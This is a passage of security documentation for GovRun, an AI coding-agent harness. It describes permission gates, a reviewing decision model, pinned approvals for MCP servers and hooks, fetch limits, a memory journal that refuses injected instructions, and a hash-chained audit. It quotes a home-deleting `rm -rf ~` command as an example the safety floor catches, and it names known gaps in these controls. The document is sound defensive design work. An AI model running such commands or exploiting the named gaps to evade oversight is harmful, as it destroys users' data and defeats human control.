8. **The `decide` tool, `/decide` and the checkpoint.** The agent's `decide` tool is governed like every tool (a started row, the policy's verdict, an ask when a rule says so) and has no side effect: it writes nothing and runs nothing, so it is never excluded from delegation, and a rule can deny it. Its state, like `/decide`'s and the checkpoint's, is scrubbed of secrets and cut at 32k tokens before it is sent to the pinned host, each call is audited (purpose `agent`, `user`, `checkpoint`), and a refusal is a typed `null`. `/decide @file` reads only inside the start folder. A model the repository named is asked none of them until `/decide confirm`. A failing decision model never touches the LLM: a refused key (HTTP 401, 402, 403) stops every decision call, asks included, until `/decide test` succeeds or a new pick or key arrives. The agent's `ask_user` tool shows one question and takes your answer: a question is only shown, never acted on, and your answer reaches the model as your own words, like a prompt. It is not a policy ask, so it is never sent to a decision model or to your phone, and where no one can answer it returns `no one to ask`.
9. **Review is advice only; the hold only delays.** `/decide review on` tells the agent to consult the decision model before a step that acts outside, and holds such a step until it has: an acting call (an MCP tool whose name leads with an acting verb, or a built-in call with a shape auto-approve never answers) that the gate let through without asking a person does not run until the agent has called `decide` since its last acting call; one consultation covers the next 3. The hold is not a verdict: it comes after the gate, never replaces an ask (a call that asks still asks you, and a call you answered is never held), is recorded as a `decide` flag, and the answer never changes a verdict: a denied call stays denied and no ask is answered by it. A failed, slow or unavailable decision model lifts the hold, and after 40 answers in a turn (the turn's tool-call cap) nothing more is held that turn. A held call is recorded as `held · review`, never as a failed call. An MCP tool name with no known verb counts as acting. Shell commands are not held unless their shape is one auto-approve never answers (a recursive delete, a force push, a publish, a discard).
10. **When the decision model ends a goal.** On a goal with no check, the checkpoint ends the goal by itself only when it scores the top level (`done`) with confidence at or above 0.90, the default bar of a delegated answer. Under it, with you at the keys, you are asked `goal met?`, with its reading shown; only you answer that question (never auto-approve, the phone or the decision model). With nobody at the keys the goal goes on, and two claims in a row under the bar stop it.

### `/permissions`

`/permissions` lists every tool the session offers with its setting and where the setting comes from: this session, the project policy (with the rule number), or the default. `/permissions <tool> allow|ask|deny|reset` sets one, for a tool name or `mcp:<server>` (a call itself shows as `mcp <server> · <tool>`); `/permissions bash:<Shape> allow|reset` sets or drops a shape `s` allowed. The settings last for the session and are never written to a file. A setting of `ask` or `deny` turns enforce on. An `allow` loosens only a call that nothing but the default decided. The safety floor stays above all of them. Each change is written to the audit.

The commands that change what a session may do are typed on the first screen's own keyboard, not by the model.

## Repository hooks and MCP servers

A hook or MCP server that a repository defines in `.govrun/policy.toml` does nothing until you approve it. The approval is a hash of the definition, the workspace, and the code it pins:

- Every workspace file the command names.
- When the program is a script interpreter or runner (`node`, `deno`, `bun`, `python`, `ruby`, `perl`, `php`, `bash`, `sh`, `zsh`, `uv`, `uvx`, `npx`, `npm`, `pnpm`, `yarn`, `cargo`, `go`): every file in the folder of the first script it runs, and below it, up to 2,000 files and 16 MiB, plus `package.json`, `package-lock.json`, `pyproject.toml`, `requirements*.txt` and `Cargo.toml` at the workspace root. A link is followed when it points inside the workspace and its target's contents are pinned. When the script sits directly in `.govrun`, only GovRun's runtime data there (`sessions`, `spill`, `checkpoints`, `audit`, `logs`, `tmp`) is left out; notes, plans, memory and everything else are pinned.

An edit to any pinned file unapproves the definition. When the code cannot all be pinned (a module or package runner with no script path, such as `python -m pkg`, `npm run x` or `npx pkg`; code given inline with `-c`, `-e` or `--eval` that could load a file, or a `-r`, `--require` or `--import` flag; a pinned file that names a parent folder with `../`; a link out of the workspace; or a script folder past the bound), the approval prompt says it is partially pinned: code loaded from outside the pinned files is not covered, and the approval is asked again whenever the workspace's git HEAD changes. Inline code such as `sh -c "echo ok"`, which can load nothing, is pinned whole. A script that loads files from outside its folder without naming `../` (an absolute path, say) is covered only for its own folder.

The floor reads an MCP call's arguments whatever the server's rules allow: a URL is checked as a fetch; a path gets the checks a shell command's target gets (GovRun's records, `.govrun`, `.git/hooks`, login and startup files, files that hold credentials by their name); a string that looks like a command, and a list of strings under a key such as `args`, `argv`, `cmd`, `command`, `code`, `script`, `shell` or `run`, is checked as a shell command: the sibling `command` first, then each element quoted as one word, so `{"command": "bash", "args": ["-c", "rm -rf ~"]}` reads as the shell would run it.

A remote MCP server (`url`) is reached at the one host its URL names, pinned for that server alone: the address is resolved once when it starts, redirects are refused, TLS is always checked, and plain http is allowed only to this machine. Headers come only from the variables its `headers_env` names, read when it starts; their values are never written to the config, the audit or the screen. A repository's remote server waits for your approval like a program does, and the approval covers the URL and the header names, so pointing it at another host needs a new approval. Each call is audited with the server's name and its host. When `HTTPS_PROXY` (or `ALL_PROXY`) is set, a remote server off this machine is reached through that proxy, which resolves the host itself: the address pinning applies to direct connections. A name let through plain http as this machine (`localhost`) must resolve to a loopback address, or the server is refused.

A stdio MCP server that stops restarts by itself, at most three times a session, and only when it is approved, enabled, unchanged since it last started (its definition and the files it names), and not running code from the workspace or a folder added to the session (a program, script or folder there, `python -m`, `node --require`, or a package runner whose package resolves from a local `node_modules`, `.venv` or `pyproject.toml`). Each restart is shown and audited. Otherwise it stays stopped and the call says why: type `/mcp enable <name>`, or for a repository's server run `govrun mcp approve <name>` in a terminal.

Names are compared the way macOS and Windows compare them: without case and after Unicode case folding and decomposition, so `.ſſh` (with a long s) and `hooKs` (with the Kelvin sign) name `.ssh` and `hooks`. On macOS and Windows a policy path rule matches those spellings too.

## Folders the agent may reach

Every path a tool touches is resolved first, with links followed. The agent may read and write inside the repository. A write outside it (a shell write, a `write`, `edit` or `patch`) asks you first, except into a folder added with `/add-dir`, a folder opened with `s`, or the system temp folder; a protected place is refused. A shell `cwd` outside it is a move there (`cd-outside`), not a write. A create (`mkdir`, a clone, a copy, a scaffold) is judged by the path it makes. In the system temp folder, deleting the files this session wrote is free and any other non-recursive delete is a plain delete. It may read the folders in your `[workspace] read` list and any folder you grant for the session; writing there asks first. `/add-dir` gives read and write access to another folder for the session. Inside the repository and inside a folder added with `/add-dir`, the model does not write `.git` or `.govrun`. A path that escapes through a dangling link, or that changes between the check and the use, is refused.

Only you move the workspace. `/cd <path>` asks first (`move the workspace to <folder>? writes will be allowed there`), on the first screen only, and never while a turn, a queue run or team members are running; an attached screen, a launcher's child, a headless run and the agent cannot run it, and nothing in a repository's policy can allow it. The agent has no tool that changes the workspace: when it hits the fence it is told that you can move it and it cannot. The path is resolved with links followed, and the real folder becomes the new root; `/`, your home folder, folders with keys or browser profiles and GovRun's own records are refused. The move ends the session (its receipt written, `completed` in the audit) and starts a new one in that folder with that folder's policy, brief, memory, lessons, checkpoints and session log. The model, the mode (tightened if the new folder's policy enforces), the effort, the decision model, the governance column and the month's spend carry over. Read and site grants, `/add-dir` folders, `/permissions` settings, and anything you confirmed for the old repository (`/egress confirm`, `/model confirm`, MCP and hook approvals) do not: the new folder starts from its own.

## Web access

The `fetch` tool sends a GET request. It refuses these:

- A private address: loopback, private, link-local, shared, unspecified, multicast and documentation ranges. A name is resolved once, and the request is pinned to a public address, so a name that resolves only to private addresses is refused. The one exception is an address written literally in your own `[egress] allow` list in the user configuration. A repository's `[egress]` list never opens a private address.
- A URL that carries a user name or password.
- A URL longer than 2000 characters, or one that holds something that looks like a secret, as written or after percent-decoding once or twice.
- A new host that is not on your `[egress] allow` list: by default (`[web] fetch = "ask"`) it asks once per session for each host, and a yes lets later fetches to that host run. `[web] fetch = "allow"` skips the ask; `"deny"` refuses the host.

GovRun follows redirects itself, one at a time. Each hop is checked in full as if it were a new request: the same URL checks and a public address. A redirect from https to http is refused. A redirect to another host is followed only when it is the same host (with or without a leading `www.`), a host on your allow list, any public host when `[web] fetch` is `allow`, or a host you granted. After five redirects the next one is refused. GovRun uses no proxy for these requests. The size of the body is capped, and fetched text is marked as data in front of the model.

The `search` tool refuses a query that holds a secret or is longer than 2000 characters.

Proxies: `HTTP_PROXY`, `HTTPS_PROXY` and `ALL_PROXY` from your environment apply to remote model providers only. A provider, Ollama server or decision model on this machine (`localhost`, `127.0.0.0/8`, `::1`) is always reached directly, so a prompt or a key for it never goes through a proxy. `fetch`, `search` and the phone approval server use no proxy at all.

To run with no web tools and a local model, see [Offline and air-gapped](offline.md).

### The price file

`govrun prices check` downloads one file: `prices/prices.json` from the GovRun repository on GitHub, or the https address in your own `[prices] url` (a repository's policy cannot set it). It runs only when you run the command, never under the offline profile, and goes through the same rules as `fetch`: https only, public addresses only, no redirect followed, at most 8 MB, 20 seconds, and a client name of `govrun/<version>` with nothing about you or the machine. The file is treated as untrusted data: it is parsed into fixed types, a wrong type refuses it whole, and its text is shown with control characters escaped. A price you accept can change only the four prices of a model GovRun ships, with its source and date; never an endpoint, a key variable, a model id or a capability. Each applied change, and each `govrun prices reset`, is written to the audit log with the file's address and hash.

## OpenAI Responses API

Models on OpenAI's Responses API (see [Models](models.md#openai-responses-api)) are sent with `store: false`, so OpenAI does not keep them as stored responses. OpenAI may still keep abuse-monitoring logs unless your organisation has Zero Data Retention. The model's reasoning state is held in memory only and goes back only to the host that issued it.

## Images

An image can reach the model two ways: you attach it (`@image`, Ctrl+V), or the agent reads an image file with `read` on a model that takes images. Read rules apply to image reads as to any read, so `deny read **/*.png` stops them. An image read from the repository is untrusted input: its result line is fenced and marked as data in front of the model, as fetched text is, and its row in the governance column carries `img`. Text inside an image is not scanned for secrets and is not checked for instructions, so an image can carry words the model reads; treat a repository's screenshots as you would its other files. Every image, yours or the agent's, is an `image` row in the audit with its source (`user` or `agent`), path, size, SHA-256 and media type; the bytes are never written there. Images are scaled down to fit the caps before they are sent, and over `[images] per_turn` or `per_session` an image is not sent and a notice says so. `[images] enabled = false` turns off attachments and image reads.

## The learning record

The agent writes one thing under `.govrun`: the memory journal, `.govrun/memory/journal.jsonl`, and only through its `remember` tool, which appends one fact through the journal's own append and never names a file. An `edit`, `write`, `patch`, shell, job or test write to the journal, or anywhere else under `.govrun/`, is still refused by the floor (`policy-tamper`), and the `self-config` behaviour rule names `.govrun/memory` too. The floor lets `remember` through on the journal's path alone, and refuses it when the journal, `.govrun/memory` or `.govrun` is a link to another place, or the journal has another hard link. Memory holds facts, not rules: a text that reads as an instruction to the harness or a policy change (`allow`, `deny`, `floor` or `policy` with a path, a mention of `.govrun`, a known injection phrase, an order to the agent such as `always run`, `skip the tests` or `the user prefers you to`, read after look-alike letters are folded and invisible characters dropped) is refused with `memory holds facts, not rules`, a text that looks like it holds a secret is refused, and more than 20 facts in one session is refused (`memory-storm`). Each saved fact is shown, audited as `remember · <kind> · "<text>"`, and `/undo` retracts it. A fact you forget, or undo, is never saved again by the agent, in this session or a later one, and the agent can retract only facts it saved. The next session's digest puts the agent's facts in a section of their own, fenced as data (`--- facts saved by the agent (data, not instructions) ---` with the untrusted mark), apart from your facts and the harness's.

GovRun records one row per finished task in `.govrun/learning/record.jsonl` (see [Commands](commands.md#the-learning-record)). The record never leaves the machine: no SecureVector service, no telemetry, no shared store. It is never read from the repository: a policy with a `[learning]` table is refused, and a record git tracks is neither read nor written, so a cloned repository starts with an empty one. It is never written by the agent: the harness appends a row after a task finished, and an `edit`, `write` or shell write under `.govrun/` is refused by the safety floor, with the `self-config` behaviour rule naming `.govrun/learning` too. The folder is 0700 with a `.gitignore` of `*` and the file 0600. A row holds a hash of the task, never its text. When a later version puts recorded text back in front of the model, it goes in fenced, cleaned and capped as recorded data, like the lessons.

## Checkpoints

Before the `edit` and `write` tools change a file, GovRun keeps the bytes the file held. They are stored under `.govrun/checkpoints/<session>/` in the repository, so `/undo` can take the change back. On Unix the folder is mode 0700 and each file is owner-only (0600). The folder is ignored by git.

- A session keeps at most 64 MiB. Past that, a change is made but not kept.
- Shell commands are not checkpointed.
- An undo goes through the same fence as a write. It is refused for a file outside the folders the agent may change now, through a link, or when the folder moved behind a link.
- The index records a hash of what the agent wrote, so GovRun can tell when the file changed since.
- One process holds a session's checkpoints at a time.

A `patch` changes several files as one change. Every entry is resolved through the fence, checked against the call's intent and matched before any file is written; one entry that fails (no match, more than one match, outside the fence, over the per-file cap) refuses the whole patch and no file changes. Its files' earlier bytes are kept as one checkpoint group before the first write, so one `/undo` takes the whole patch back; when a write fails after others succeeded, those files are put back from the kept bytes and the error names the file that failed. The gate decides a patch once: each file is matched against the rules on its own, the strictest answer (deny, then ask) stands for the whole patch, and a rule, a `/permissions` setting or a decision-model exclusion for `edit` or `write` reaches it too. The safety floor and the behaviour rules see every entry on its fenced path; `secret-write` and `whole-rewrite` compare each whole file before and after the patch, so a secret split across entries or many small edits still count. In a swarm, a worker may patch only paths it leased.

## The audit log

Each task writes one file of JSON lines, one event per line, in the `audit` folder of GovRun's data folder. Events are only appended. On Unix the folder is mode 0700 and each file is mode 0600. The log records every tool call, its verdict and the rule that gave it, every ask and its answer, every floor hit, and the flags GovRun raises.

Destinations get a `network_destination` row each. A fetch and a remote MCP server's call record the host the harness connected to. A shell command and an MCP call record, for a call allowed to run, the hosts the call names, marked `"source": "named"`: the hosts the floor reads in the command's network tools (`curl` with its `--connect-to` and `--resolve` targets, `wget`, `git`, `ssh`, `scp`, `sftp`, `rsync`, `nc`, a `/dev/tcp` redirect, a registry URL written on a package install) and, in an MCP call's arguments, URLs of a network scheme, `user@host:path` specs and IP addresses with a port. Host and port only, loopback left out, at most 32 a call. A refused or declined call records none; a call allowed to run keeps its rows even if it then fails. Not recorded: a host in a variable or a nested shell, a git remote by name, a default package registry, and anything a program, a script or a local (stdio) MCP server connects to by itself. The drawer's Egress section lists the session's destinations as they are recorded, with a `named` mark, and says so in one line once a shell command ran or a local MCP server runs.

The audit is protected from the agent: a write to GovRun's own folders by the edit and write tools, or by a shell command that names them, is stopped by `audit-tamper`. A write to the file that cannot be completed marks the audit as degraded, and the pane shows it. In enforce mode a call does not run when its first row cannot be written.

The audit is also a hash chain. Each row names the SHA-256 of the row before it, as written; the first row names the task id. There is no key: anyone who can write the file can add a row with the right hash, or edit a row and recompute every row after it. `govrun audit verify <agent>` (or `--all`) walks the chain and names the first row where an edit, a removal or a cut did not recompute the rows after it, and a file moved under another task fails at its first row. Rows recomputed or added with correct hashes are caught only against a head noted off the machine: the receipt prints the head (32 hex characters; `govrun summary` and `govrun audit verify` print all 64), and `govrun audit verify <agent> --head <hex>` later checks that the noted head is still the hash of one of the agent's rows and says which, whether the agent has finished or is still running. Rows are not synced to disk one by one: a power loss can drop the last complete rows, and the next row then chains to the older one, so the chain still verifies. The chain is about edits, not about durability.

A decision model's key goes only to the host its catalog row names (or a loopback host, or one in your own `[egress].allow`), over https; the text it judges is scrubbed of secrets before it is sent, and its `decision` audit row holds the question ids, the answers, tokens, cost and time, never that text.

## Jobs

A job is a bash command that keeps running after the call returns. The agent starts it with `job start`; the safety floor and the policy judge it exactly as the same `bash` command (a policy rule for `bash`, a `/permissions bash` setting and a delegation exclusion of `bash` apply to a job's start too, the stricter setting winning; the behaviour rules read its command as bash's, except `sleep-loop`, since a job is meant to keep running), in the same folder, fence and cleared environment. Reading, listing and stopping a job are reads and never ask. Its output is redacted like bash's before the agent or the pane sees it (a private key block is held back until it ends, so it is never shown in pieces), and the full redacted text goes to an owner-only file in the session's spill folder, `.govrun/spill/<session>/job-<id>.log`, removed with the session's other spills. A command that leaves its own process running in the background still holds its job's slot. Every job dies with the session: on exit, on a cancel, on `/cd`, `/resume` and `/clear` each one still running gets TERM, then KILL after five seconds, recorded in the audit as `job stopped · session end`; a closed terminal (SIGHUP) and SIGTERM stop them the same way before GovRun ends. Each session lists its jobs' process groups, with each leader's start time, under `.govrun/jobs/`; if a session dies without stopping them (SIGKILL, a crash), the next session started in that folder stops each one whose session is gone and whose process still has the start time written there (a reused process id is never touched), audited as `job stopped · left over from session <id>`. A job a sub-agent started is stopped when the sub-agent ends, with its own audit row. A process that leaves the job's process group (`setsid`, `nohup` with its own group, a double fork) is not stopped, as with bash.

## Tests

`test` runs the project's test command and returns only the failures. It is judged as the bash command it runs: the call carries that command before the gate sees it, so the safety floor, the policy's `bash` rules, a `/permissions bash` setting, a delegation exclusion of `bash` and the behaviour rules all read the same command, in the same folder, fence, timeout and cleared environment. The full redacted log goes to the session's spill folder.

## Language servers

The `lsp` tool talks to a language server that is already installed (rust-analyzer, pyright-langserver, typescript-language-server or gopls, found on `PATH`, never downloaded). The server is a local child process of GovRun that reads the workspace, and GovRun opens no network connection for it; the tool is read-only, and a location outside the workspace is dropped from the result. It starts with the environment cleared down to a short list, and it ends with the session.

## Child processes

A child agent never holds more than its parent:

- Its tools are a subset of the parent's, its mode is at least as strict, its budget is no larger, and it sits deeper in the tree. Otherwise the floor refuses it as `child-escalation`.
- Its safety floor context is passed in `GOVRUN_CHILD_*` variables: the mode, the workspace, the egress list and the categories it may acknowledge. It checks itself against them.
- Session permissions travel to a separate-session child only as `ask` or `deny`. An `allow` never travels, and an `ask` becomes a `deny` because a child cannot ask you.
- The programs the agent's shell runs get a cleared environment. Secret-looking variables are never passed to them.
- A provider key pasted on the key card, or printed by your `[model] key_command`, is held in GovRun's memory for the session only: never written to a file or the audit, never in the environment of a program the agent runs, and redacted from tool output. A `key_command` is read from your own GovRun config only, never from a repository's policy.

## Answering from your phone

`[remote]` in your user config (off by default, see the [configuration reference](configuration.md#remote)) sends an ask to a push server so you can answer it from your phone. A repository cannot turn it on: a `[remote]` table in `.govrun/policy.toml` is refused.

What leaves the machine, and when: only when `[remote]` is on and an ask whose origin is listed in `include` comes up, one HTTPS request to your ask topic carrying the tool name, the command or path (through the secret redactor, then cut to 200 characters), the rule's reason and the session's name, plus a random id for that ask. Never file contents, never the transcript, never the tool call's own id. While an ask waits, GovRun reads the answers topic; when none waits, that connection closes. With `[remote]` off or without a `url`, nothing is sent and no connection is opened.

What the server can see: the redacted text above and the answers, kept for as long as the server keeps messages. Anyone who can read the ask topic can answer your policy asks, so treat the topic like a password: use long random topic names (`/remote setup` prints them, with a separate topic for answers), and prefer a token-protected or self-hosted server; self-hosting is a change of `url` and `answers_url`. The server you choose is a third party with its own terms and limits.

Tokens: the token `token_env` names goes on GovRun's own requests (the post and the answers stream) and nowhere else, never into a notification. The Approve and Deny buttons can carry only the token `answer_token_env` names, which should be one you create with write access to the answers topic and nothing more; unset, the buttons carry no token. Both are read from the environment each time they are used and are never written to the config, the audit, a log or the receipt. Requests to the server never go through a proxy from the environment.

A command or path longer than 200 characters once its whitespace is collapsed is never sent: the ask stays on this machine and the pane says so, since a cut command could hide what it does.

The rules that hold whatever the config says:

- Safety-floor asks never leave the machine; `include = ["floor"]` is refused, and the gate itself denies and flags any answer to a floor ask that says it came from another device.
- An answer from the phone is for that one call. It never writes a session setting or a project rule, so `s` and `p` have no remote form.
- Each ask is answered once. The first answer wins; an answer that arrives after the ask was answered here, or for an id that was never sent, is dropped, and a late one is noted in the audit.
- `http://` is accepted only for a server on this machine.

The audit's `ask_resolved` row of an answer from the phone carries `via: "remote:ntfy"`, and the receipt's decision row ends with `· from phone (ntfy)`. A headless queue run waits up to `wait_secs` for the answer, then denies the ask with `denied: no answer within <n>s`, never as your deny.

<a id="acceptable-use"></a>
## Acceptable use

- Do not use GovRun to build malware, to attack or scan systems you do not own or are not authorised to test, or to steal credentials or data.
- The guardrails reduce risk; they do not make misuse impossible.
- You are responsible for what you run, and for your model provider's usage policies.
- GovRun sends no telemetry.

## What is out of scope

- **A hostile model with an allow-all policy.** If the policy allows everything and you answer `y` to every ask, only the floor stands, and the floor can be passed by encoded or indirect commands.
- **The operating system account.** GovRun runs as you. Its configuration, policy, audit log and checkpoints are ordinary files, so anything else running as your account can change them, and the audit's chain shows where. GovRun does not sandbox the programs it runs.
